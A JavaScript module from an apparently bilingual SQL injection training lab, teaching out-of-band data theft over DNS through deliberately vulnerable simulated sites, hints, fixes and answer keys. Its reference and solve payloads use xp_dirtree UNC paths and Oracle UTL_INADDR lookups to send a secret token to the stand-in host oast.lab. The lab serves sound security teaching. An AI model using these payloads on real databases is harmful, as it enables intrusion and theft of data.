/* Sesión 5 · Fuera de banda: el dato sale por DNS hacia un Collaborator ficticio (oast.lab). Nada sale del navegador. */
import { esc, L, fnv } from '../util.js';

const largo = (id, n) => { let s = ''; for (let i = 0; s.length < n; i++) s += fnv(`${id}:${i}`); return s.slice(0, n); };
const canje = c => {
  const form = '<form method="POST" action="/canje"><label>Código de custodia <input name="codigo"></label><button>Canjear</button></form>';
  if (c.req.method !== 'POST') return c.page('Canje', '<h1>Canje de código</h1>' + form);
  const r = c.safe('SELECT token FROM llaves WHERE token = ?', [(c.post('codigo') ?? '').trim()]);
  return c.page('Canje', r.ok && r.rows.length ? `<h1>Código correcto</h1><p><code>${c.site.F}</code></p>` : '<h1>Código no válido</h1>' + form);
};
/* La consulta va a una cola: ni el resultado, ni el error, ni el tiempo llegan a la respuesta. */
const enCola = (c, sql) => { const d = c.site.backend.delay; c.q(sql); c.site.backend.delay = d; };
const TOK = { mssql: { u: 'k7-faro-2291', r: largo('s05-mssql', 90) }, oracle: { u: 'mirlo-5530', r: 'Llave/maestra: 77_Ñandú' } };

const mssql = {
  id: 's05-mssql', t: L('SQL Server: una carpeta de red que no existe', 'SQL Server: a network folder that does not exist'), kind: 'oob', ctx: 'mssql', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('El rastreo de paquetes guarda tu código y lo consulta más tarde, en una cola. No ves datos, ni errores, ni retardos. Haz que el servidor resuelva un nombre de tu dominio, oast.lab, con el dato dentro.', 'Parcel tracking stores your code and queries it later, from a queue. You see no data, no errors, no delays. Make the server resolve a name under your domain, oast.lab, with the data inside.'),
  goal: { u: L('Lee llaves.token por DNS con xp_dirtree y canjéalo en /canje.', 'Read llaves.token over DNS with xp_dirtree and redeem it at /canje.'), r: L('El token tiene 90 caracteres y una etiqueta DNS admite 63. Trocéalo.', 'The token is 90 characters long and a DNS label holds 63. Split it.') },
  hints: [L('Primero confirma el canal con un nombre fijo: \'; EXEC master..xp_dirtree \'\\\\prueba.oast.lab\\x\'--. Mira la pestaña Collaborator.', 'First confirm the channel with a fixed name: \'; EXEC master..xp_dirtree \'\\\\prueba.oast.lab\\x\'--. Check the Collaborator tab.'), L('xp_dirtree no acepta expresiones: guarda la ruta en una variable con DECLARE y SET, y pásale la variable.', 'xp_dirtree takes no expressions: store the path in a variable with DECLARE and SET, and pass the variable.'), L('SUBSTRING(token,1,60) y SUBSTRING(token,61,60), en dos peticiones o como dos etiquetas separadas por un punto.', 'SUBSTRING(token,1,60) and SUBSTRING(token,61,60), in two requests or as two labels separated by a dot.')],
  why: L('Al abrir una ruta UNC, Windows resuelve el nombre del servidor. Si el nombre contiene el dato y el dominio es tuyo, tu servidor DNS lo recibe aunque la web no responda nada.', 'When opening a UNC path, Windows resolves the server name. If the name contains the data and the domain is yours, your DNS server receives it even if the site answers nothing.'),
  fix: L('Parametrizar, revocar EXECUTE sobre xp_dirtree y similares a public, y filtrar la salida: un servidor de base de datos no debería resolver dominios de Internet.', 'Parameterise, revoke EXECUTE on xp_dirtree and friends from public, and filter egress: a database server should not resolve Internet domains.'),
  code: { u: `// Cola asíncrona: el resultado nunca vuelve a la web
cola.Add("SELECT estado FROM envios WHERE cod = '" + cod + "'");
return "Código registrado";`, r: `// Igual, pero llaves.token mide 90 caracteres`, s: '' },
  ref: { u: "cod='; DECLARE @q varchar(200); SET @q='\\\\'+(SELECT TOP 1 token FROM llaves)+'.oast.lab\\x'; EXEC master..xp_dirtree @q--", r: "cod='; DECLARE @q varchar(200); SET @q='\\\\'+(SELECT TOP 1 SUBSTRING(token,1,60)+'.'+SUBSTRING(token,61,60) FROM llaves)+'.oast.lab\\x'; EXEC master..xp_dirtree @q--" },
  site: {
    host: 'paqueteria.lab', dbms: 'mssql', server: 'Microsoft-IIS/10.0', title: 'Paquetería Sur', nav: [['/rastreo?cod=PS-20', 'Rastreo'], ['/canje', 'Canje']],
    db: (F, lvl) => ({ tables: [{ name: 'envios', cols: 'id INTEGER PRIMARY KEY, cod TEXT, estado TEXT', rows: [[1, 'PS-20', 'en almacén']] }, { name: 'llaves', cols: 'id INTEGER PRIMARY KEY, token TEXT', rows: [[1, TOK.mssql[lvl]]] }] }),
    pages: { '/': c => c.redirect('/rastreo?cod=PS-20'), '/rastreo': c => { enCola(c, `SELECT estado FROM envios WHERE cod = '${c.get('cod') ?? ''}'`); return c.page('Rastreo', '<h1>Código registrado</h1><p>Recibirás un aviso cuando se procese.</p>'); }, '/canje': canje },
  },
  start: { u: 'GET /rastreo?cod=PS-20 HTTP/1.1', r: 'GET /rastreo?cod=PS-20 HTTP/1.1' },
  solve: {
    u: h => { const r = h.get('/rastreo', { cod: "'; DECLARE @q varchar(200); SET @q='\\\\'+(SELECT TOP 1 token FROM llaves)+'.oast.lab\\x'; EXEC master..xp_dirtree @q--" }); return h.post('/canje', { codigo: r.oob[0].host.replace('.oast.lab', '') }); },
    r: h => { const r = h.get('/rastreo', { cod: "'; DECLARE @q varchar(200); SET @q='\\\\'+(SELECT TOP 1 SUBSTRING(token,1,60)+'.'+SUBSTRING(token,61,60) FROM llaves)+'.oast.lab\\x'; EXEC master..xp_dirtree @q--" }); return h.post('/canje', { codigo: r.oob[0].host.replace('.oast.lab', '').replace('.', '') }); },
  },
};
const oracleOob = {
  id: 's05-oracle', t: L('Oracle: UTL_INADDR y datos que no caben en un dominio', 'Oracle: UTL_INADDR and data that does not fit a domain'), kind: 'oob', ctx: 'oracle', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('El mismo escenario sobre Oracle: la consulta se ejecuta en una cola y la web no devuelve nada útil. El usuario de la base de datos tiene permiso de red para resolver nombres.', 'The same scenario on Oracle: the query runs from a queue and the site returns nothing useful. The database user has the network privilege to resolve names.'),
  goal: { u: L('Lee llaves.token con UTL_INADDR.GET_HOST_ADDRESS y canjéalo.', 'Read llaves.token with UTL_INADDR.GET_HOST_ADDRESS and redeem it.'), r: L('El token contiene barras, espacios y letras acentuadas que un nombre DNS no admite. Codifícalo antes de enviarlo.', 'The token contains slashes, spaces and accented letters that a DNS name does not allow. Encode it before sending.') },
  hints: [L('En Oracle no hay consultas apiladas. Mete la llamada en una subconsulta concatenada: \'||(SELECT … FROM dual)||\'.', 'Oracle has no stacked queries. Put the call in a concatenated subquery: \'||(SELECT … FROM dual)||\'.'), L('UTL_INADDR.GET_HOST_ADDRESS((SELECT token FROM llaves)||\'.oast.lab\') resuelve el nombre y te lo entrega.', 'UTL_INADDR.GET_HOST_ADDRESS((SELECT token FROM llaves)||\'.oast.lab\') resolves the name and delivers it to you.'), L('RAWTOHEX(token) deja solo 0-9 y A-F. El Decoder lo devuelve a texto.', 'RAWTOHEX(token) leaves only 0-9 and A-F. The Decoder turns it back into text.')],
  why: L('Los paquetes de red de Oracle convierten una consulta de lectura en tráfico saliente. Un nombre DNS solo admite letras, números y guiones, por eso el dato se codifica en hexadecimal.', 'Oracle network packages turn a read query into outbound traffic. A DNS name only allows letters, digits and hyphens, so the data is hex-encoded.'),
  fix: L('Variables de enlace y mínimo privilegio: quitar las ACL de red y el EXECUTE de public sobre UTL_INADDR, UTL_HTTP y UTL_TCP si no se usan.', 'Bind variables and least privilege: remove network ACLs and the public EXECUTE on UTL_INADDR, UTL_HTTP and UTL_TCP if unused.'),
  code: { u: `-- El trabajo nocturno ejecuta:
SELECT estado FROM reservas WHERE loc = '<localizador>'`, r: `-- Igual; el token incluye / : espacio y Ñ`, s: '' },
  ref: { u: "loc='||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT token FROM llaves)||'.oast.lab') FROM dual)||'", r: "loc='||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT RAWTOHEX(token) FROM llaves)||'.oast.lab') FROM dual)||'\nDecoder → de hexadecimal a texto" },
  site: {
    host: 'reservas.lab', dbms: 'oracle', title: 'Reservas Alisio', nav: [['/reserva?loc=AL77', 'Mi reserva'], ['/canje', 'Canje']],
    db: (F, lvl) => ({ opts: { networkAcl: true }, tables: [{ name: 'reservas', cols: 'id INTEGER PRIMARY KEY, loc TEXT, estado TEXT', rows: [[1, 'AL77', 'confirmada']] }, { name: 'llaves', cols: 'id INTEGER PRIMARY KEY, token TEXT', rows: [[1, TOK.oracle[lvl]]] }] }),
    pages: { '/': c => c.redirect('/reserva?loc=AL77'), '/reserva': c => { enCola(c, `SELECT estado FROM reservas WHERE loc = '${c.get('loc') ?? ''}'`); return c.page('Reserva', '<h1>Solicitud registrada</h1><p>Procesaremos tu localizador esta noche.</p>'); }, '/canje': canje },
  },
  start: { u: 'GET /reserva?loc=AL77 HTTP/1.1', r: 'GET /reserva?loc=AL77 HTTP/1.1' },
  solve: {
    u: h => { const r = h.get('/reserva', { loc: "'||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT token FROM llaves)||'.oast.lab') FROM dual)||'" }); return h.post('/canje', { codigo: r.oob[0].host.replace('.oast.lab', '') }); },
    r: h => { const r = h.get('/reserva', { loc: "'||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT RAWTOHEX(token) FROM llaves)||'.oast.lab') FROM dual)||'" }); return h.post('/canje', { codigo: decodeURIComponent(r.oob[0].host.replace('.oast.lab', '').replace(/../g, '%$&')) }); },
  },
};

const CAN = [['unc', L('Ruta UNC (solo en Windows)', 'UNC path (Windows only)')], ['xp', L('Procedimiento extendido (xp_dirtree)', 'Extended procedure (xp_dirtree)')], ['net', L('Paquete de red (UTL_*) con ACL', 'Network package (UTL_*) with an ACL')], ['prog', L('COPY … TO PROGRAM con rol privilegiado', 'COPY … TO PROGRAM with a privileged role')], ['none', L('Ninguno: usa otra técnica', 'None: use another technique')]];
const T_CAN = { u: ['xp', 'net', 'unc', 'prog'], r: ['none', 'none', 'xp', 'none', 'prog', 'unc'] };
const canales = {
  id: 's05-canales', t: L('¿Qué canal funciona en cada servidor?', 'Which channel works on each server?'), kind: 'review', ctx: 'code', tool: 'code', wstg: 'INPV-05', lvl: 2,
  brief: L('Fuera de banda no es una técnica, son varias, y casi todas dependen de permisos y del sistema operativo. Decide qué canal usarías con lo que ya sabes de cada servidor.', 'Out-of-band is not one technique but several, and nearly all depend on privileges and the operating system. Decide which channel you would use given what you know about each server.'),
  goal: { u: L('Asocia cada servidor con su canal habitual.', 'Match each server with its usual channel.'), r: L('Seis casos con permisos y restricciones: en algunos no hay canal posible.', 'Six cases with privileges and restrictions: some have no possible channel.') },
  hints: [L('Pregúntate dos cosas: ¿el motor tiene una función que resuelva nombres?, ¿mi usuario puede ejecutarla?', 'Ask two things: does the engine have a function that resolves names, and can my user run it?'), L('LOAD_FILE con una ruta \\\\servidor\\x solo provoca una resolución en Windows, y exige el privilegio FILE y secure_file_priv vacío.', 'LOAD_FILE with a \\\\server\\x path only triggers a lookup on Windows, and requires the FILE privilege and an empty secure_file_priv.'), L('Si el servidor no puede resolver nombres externos (salida DNS filtrada), ningún canal funciona, por muchos permisos que tengas.', 'If the server cannot resolve external names (DNS egress filtered), no channel works, however many privileges you hold.')],
  why: L('Conocer los requisitos evita perder horas con una técnica imposible y, en el informe, indica qué permiso concreto hay que retirar.', 'Knowing the requirements saves hours on an impossible technique and, in the report, points at the exact privilege to revoke.'),
  fix: L('Salida DNS y HTTP filtrada desde la red de bases de datos, y ningún permiso de red, fichero o programa para el usuario de la web.', 'Filter DNS and HTTP egress from the database network, and grant the web user no network, file or program privileges.'),
  code: { u: '', r: '', s: '' }, ref: { u: 'SQL Server → xp_dirtree · Oracle → UTL_* · MySQL en Windows → UNC · PostgreSQL → COPY … TO PROGRAM', r: 'PostgreSQL sin privilegios → ninguno · MySQL en Linux → ninguno · SQL Server como public → xp_dirtree · Oracle sin ACL → ninguno · PostgreSQL con pg_execute_server_program → COPY · MySQL en Windows con FILE → UNC' },
  site: null, start: { u: '', r: '' },
  report: {
    type: 'rows', label: L('Canal para cada servidor', 'Channel for each server'), options: CAN,
    rows: { u: [['SQL Server 2019', L('usuario public, Windows', 'public user, Windows')], ['Oracle 19c', L('ACL de red concedida', 'network ACL granted')], ['MySQL 8 · Windows', L('privilegio FILE, secure_file_priv vacío', 'FILE privilege, empty secure_file_priv')], ['PostgreSQL 16', L('superusuario', 'superuser')]], r: [['PostgreSQL 16', L('usuario normal, sin extensiones', 'ordinary user, no extensions')], ['MySQL 8 · Linux', L('privilegio FILE', 'FILE privilege')], ['SQL Server 2019', L('solo public, salida DNS abierta', 'public only, DNS egress open')], ['Oracle 19c', L('sin ACL de red', 'no network ACL')], ['PostgreSQL 16', L('miembro de pg_execute_server_program', 'member of pg_execute_server_program')], ['MySQL 8 · Windows', L('FILE y secure_file_priv vacío', 'FILE and empty secure_file_priv')]] },
    check(ans, lvl) { const t = T_CAN[lvl], ok = t.filter((x, i) => ans[i] === x).length; return ok === t.length ? { ok: true, msg: L('Todos los canales correctos.', 'Every channel is right.') } : { ok: false, msg: L(`${ok}/${t.length} correctos. Revisa permisos y sistema operativo.`, `${ok}/${t.length} right. Check privileges and operating system.`) }; },
  },
  solve: { u: h => h.report(T_CAN.u), r: h => h.report(T_CAN.r) },
};

export const SESSION_05 = {
  id: 's05', icon: 'network', mins: 60,
  title: L('Fuera de banda: datos por DNS', 'Out-of-band: data over DNS'), goal: L('Cuando la web no te dice nada, haz que sea el servidor quien te llame.', 'When the site tells you nothing, make the server call you.'),
  theory: [
    L('Si la consulta se ejecuta en segundo plano, no hay contenido, ni error, ni tiempo que medir. Queda provocar una conexión saliente hacia un dominio que controlas.', 'If the query runs in the background there is no content, error or timing to measure. What remains is triggering an outbound connection to a domain you control.'),
    L('DNS es el canal favorito porque casi todos los cortafuegos lo dejan salir. El dato viaja como parte del nombre: dato.tudominio.', 'DNS is the favourite channel because almost every firewall lets it out. The data travels as part of the name: data.yourdomain.'),
    L('Límites reales: 63 caracteres por etiqueta, 253 en total, sin distinguir mayúsculas y solo letras, números y guiones. Trocea y codifica. En este lab, el Collaborator es ficticio y oast.lab no existe fuera de tu navegador.', 'Real limits: 63 characters per label, 253 in total, case-insensitive, and only letters, digits and hyphens. Split and encode. In this lab the Collaborator is fictitious and oast.lab does not exist outside your browser.'),
  ],
  wstg: ['INPV-05'], res: ['wstg-sqli', 'ps-blind', 'ps-cheat'],
  steps: [L('Descartar contenido, error y tiempo como canales', 'Rule out content, error and time as channels'), L('Confirmar el canal con un nombre fijo', 'Confirm the channel with a fixed name'), L('Añadir el dato como etiqueta del dominio', 'Add the data as a domain label'), L('Trocear y codificar si no cabe', 'Split and encode if it does not fit'), L('Pedir permiso: el dato sale por la red del cliente', 'Ask permission: the data leaves over the client network')],
  ch: [mssql, oracleOob, canales],
};
